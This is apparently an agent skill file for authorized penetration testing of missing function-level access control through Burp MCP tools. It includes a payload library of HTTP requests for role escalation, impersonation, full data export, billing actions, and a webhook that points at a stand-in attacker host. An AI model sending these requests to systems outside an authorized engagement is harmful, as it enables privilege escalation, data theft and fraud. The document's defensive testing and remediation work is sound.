---
skill: missing-function-level-access-control
name: Missing Function-Level Access Control Testing
version: 1.0.0
category: authorization
severity: critical
owasp: [A01:2021]
cwe: [CWE-862, CWE-285]
tags: [vapt, authz, function-level, missing-authz]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents]
inputs: [target, endpoints, roles, test_accounts]
outputs: [findings.json, poc/, evidence/]
---

# Missing Function-Level Access Control

## Purpose
Detect endpoints/functions that perform sensitive operations but lack
any authz check — accessible to any authenticated user (or
unauthenticated).

## When to Use
- Any state-changing endpoint (`POST`/`PUT`/`PATCH`/`DELETE`).
- Any endpoint returning sensitive data.
- Any admin/privileged function.
- Any endpoint the UI hides from low-priv users.
- Any API endpoint behind a different URL than the UI uses.

## Preconditions & Signals
- UI hides the button but endpoint is reachable.
- Endpoint returns 200 for everyone.
- Different URLs for UI vs API (admin UI at `/admin`, API at
  `/api/users` with no admin prefix).
- Role check only in frontend.
- Endpoint doesn't return 401/403 for unauthorized users.

## Agent Workflow
1. **Enumerate all endpoints** via `get_sitemap` + `get_proxy_history`.
2. **For each endpoint, test with**:
   - No auth (unauthenticated)
   - Low-priv account
   - Admin account (as baseline)
3. **Classify**:
   - 401/403 for unauth — good (authN check exists)
   - 200 for unauth — missing authN (critical)
   - 401/403 for low-priv — good (authz check exists)
   - 200 for low-priv — missing function-level authz (critical)
   - 200 for admin — expected
4. **Focus on state-changing endpoints** — `POST`, `PUT`, `PATCH`,
   `DELETE`.
5. **Test with low-priv** — if 200 and state changes → confirmed.
6. **Test without auth** — if 200 and state changes → confirmed
   (authN missing).
7. **Test method bypass** — `GET` returns 403, `POST` returns 200
   (or vice versa).
8. **Test API vs UI divergence** — UI at `/admin/users`, API at
   `/api/users` without admin prefix — does API enforce role?
9. **Test internal endpoints** — `/api/internal/*`, `/api/debug/*`,
   `/api/test/*`, `/api/dev/*` — do they enforce role?
10. **Test `/actuator/*` and debug endpoints** — do they require auth?
11. **Confirm** — low-priv user performs the function.
12. **Evidence** — low-priv session, endpoint, response, state change
    confirmation.

## Payload Library

**State-changing endpoints to test**
```
POST   /api/users
PUT    /api/users/1
PATCH  /api/users/1
DELETE /api/users/1
POST   /api/users/create
POST   /api/users/invite
POST   /api/users/role
POST   /api/admin/users
DELETE /api/admin/users/1
POST   /api/billing/charge
POST   /api/payments/refund
POST   /api/export
POST   /api/import
POST   /api/settings
PUT    /api/settings
POST   /api/webhooks
DELETE /api/webhooks/1
POST   /api/api-keys
DELETE /api/api-keys/1
POST   /api/tokens
POST   /api/impersonate
```

**Test with no auth**
```http
POST /api/users HTTP/1.1
Content-Type: application/json

{"username":"newuser","password":"..."}
```
(If 200 → authN missing.)

**Test with low-priv**
```http
POST /api/users HTTP/1.1
Authorization: Bearer <LOW_PRIV_JWT>
Content-Type: application/json

{"username":"newuser","password":"..."}
```
(If 200 → authz missing.)

**Method bypass**
```http
GET /api/users  -> 401
POST /api/users -> 200 (missing authz on POST)
```
and vice versa.

**API vs UI divergence**
```
UI:  GET  /admin/users  (admin-only, UI checks role)
API: GET  /api/users    (returns all users — no role check)
```

**Internal endpoints**
```
GET  /api/internal/users
GET  /api/internal/config
GET  /api/debug/users
GET  /api/debug/config
GET  /api/test/users
GET  /api/dev/users
GET  /actuator
GET  /actuator/env
GET  /actuator/mappings
GET  /actuator/beans
GET  /actuator/heapdump
GET  /actuator/threaddump
```

**No-auth test — DELETE**
```http
DELETE /api/users/1 HTTP/1.1
```
(If 200 → authN missing on DELETE.)

**No-auth test — PUT**
```http
PUT /api/users/1 HTTP/1.1
Content-Type: application/json

{"email":"attacker@example.com"}
```

**No-auth test — PATCH**
```http
PATCH /api/users/1 HTTP/1.1
Content-Type: application/json

{"role":"admin"}
```

**Low-priv test — impersonate**
```http
POST /api/impersonate HTTP/1.1
Authorization: Bearer <LOW_PRIV_JWT>
Content-Type: application/json

{"user_id":1}
```
(If 200 → impersonation without admin.)

**Low-priv test — export all data**
```http
POST /api/export HTTP/1.1
Authorization: Bearer <LOW_PRIV_JWT>
Content-Type: application/json

{"format":"csv","scope":"all"}
```
(If 200 with all users' data → missing authz.)

**Low-priv test — API key creation for other users**
```http
POST /api/api-keys HTTP/1.1
Authorization: Bearer <LOW_PRIV_JWT>
Content-Type: application/json

{"user_id":1,"scopes":["admin"]}
```

**Low-priv test — webhook creation**
```http
POST /api/webhooks HTTP/1.1
Authorization: Bearer <LOW_PRIV_JWT>
Content-Type: application/json

{"url":"https://attacker.example/hook","events":["user.created","user.deleted"]}
```

**Low-priv test — settings**
```http
PUT /api/settings HTTP/1.1
Authorization: Bearer <LOW_PRIV_JWT>
Content-Type: application/json

{"allow_registration":true,"admin_email":"attacker@example.com"}
```

**Low-priv test — role change**
```http
POST /api/users/1/role HTTP/1.1
Authorization: Bearer <LOW_PRIV_JWT>
Content-Type: application/json

{"role":"admin"}
```

**Low-priv test — billing**
```http
POST /api/billing/charge HTTP/1.1
Authorization: Bearer <LOW_PRIV_JWT>
Content-Type: application/json

{"amount":100,"currency":"USD"}
```

**Low-priv test — refund**
```http
POST /api/payments/refund HTTP/1.1
Authorization: Bearer <LOW_PRIV_JWT>
Content-Type: application/json

{"payment_id":"...","amount":100}
```

**Low-priv test — delete**
```http
DELETE /api/users/1 HTTP/1.1
Authorization: Bearer <LOW_PRIV_JWT>
```

**Low-priv test — GraphQL mutation**
```graphql
mutation {
  updateUser(id: "1", role: "admin") { id role }
}
```
(With low-priv token.)

**Low-priv test — GraphQL admin query**
```graphql
query {
  allUsers { id email role }
}
```

**Low-priv test — WebSocket admin message**
```json
{"type":"admin.list_users"}
```

**Low-priv test — gRPC admin call**
```
grpc AdminService/ListUsers  (with low-priv metadata)
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| No-auth request returns 200 with data/action | AuthN missing |
| Low-priv request returns 200 with data/action | Authz missing |
| Low-priv request 200 but no data | Check body — might be authz |
| Method bypass returns 200 | Method-level authz gap |
| API returns 200 while UI is blocked | Missing function-level authz |
| Internal endpoint returns 200 | Debug endpoint exposed |
| Actuator returns 200 | Actuator exposed |

## False Positives
- Endpoint is genuinely public (health check, static asset).
- Endpoint returns 200 but response is empty / error page.
- Endpoint requires CSRF token; without it returns 403.
- Endpoint requires custom header you didn't send.
- Endpoint returns 200 but performs no action (no-op).
- WAF blocks the request (retry with encoding).
- Actuator exposed but only returns health check (low impact).

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` to enumerate all endpoints.
- `send_http1_request` for each probe with:
  - No auth (empty cookies, no Authorization)
  - Low-priv session
  - Admin session (baseline)
- `set_active_editor_contents` for Repeater; use with Intruder for
  method/path variants.
- Compare responses across auth states.

## Reporting
Endpoint, method, auth state (unauth / low-priv / admin), response
evidence, state change confirmation (e.g., user created), impact
(unauthorized action, data disclosure), CVSS.

## Remediation
- Enforce authz centrally in middleware; deny by default.
- Apply authz to every endpoint (not just UI-visible).
- Method-level authz (per HTTP method).
- API endpoints must enforce same authz as UI.
- Do not rely on UI hiding for authz.
- Remove debug / internal endpoints from production.
- Actuator: restrict to internal network or require auth.
- Return 403 for insufficient privilege.
- Log and alert on authz failures.
- For state-changing actions, require CSRF token.
- Use allowlist of allowed roles per endpoint.
- Test authz in CI (contract tests).

## Safety & Rules
- Authorized scope only.
- Use provided test accounts.
- Do not perform destructive actions on real data.
- For state-changing tests, use test data only.
- Stop at proof; do not persist.
- Clean up test artifacts (e.g., created users, modified settings).
- Log every request.

## References
- OWASP ASVS V4.1.3
- CWE-862 / CWE-285
- OWASP Top 10 A01:2021
- PortSwigger: "Access control"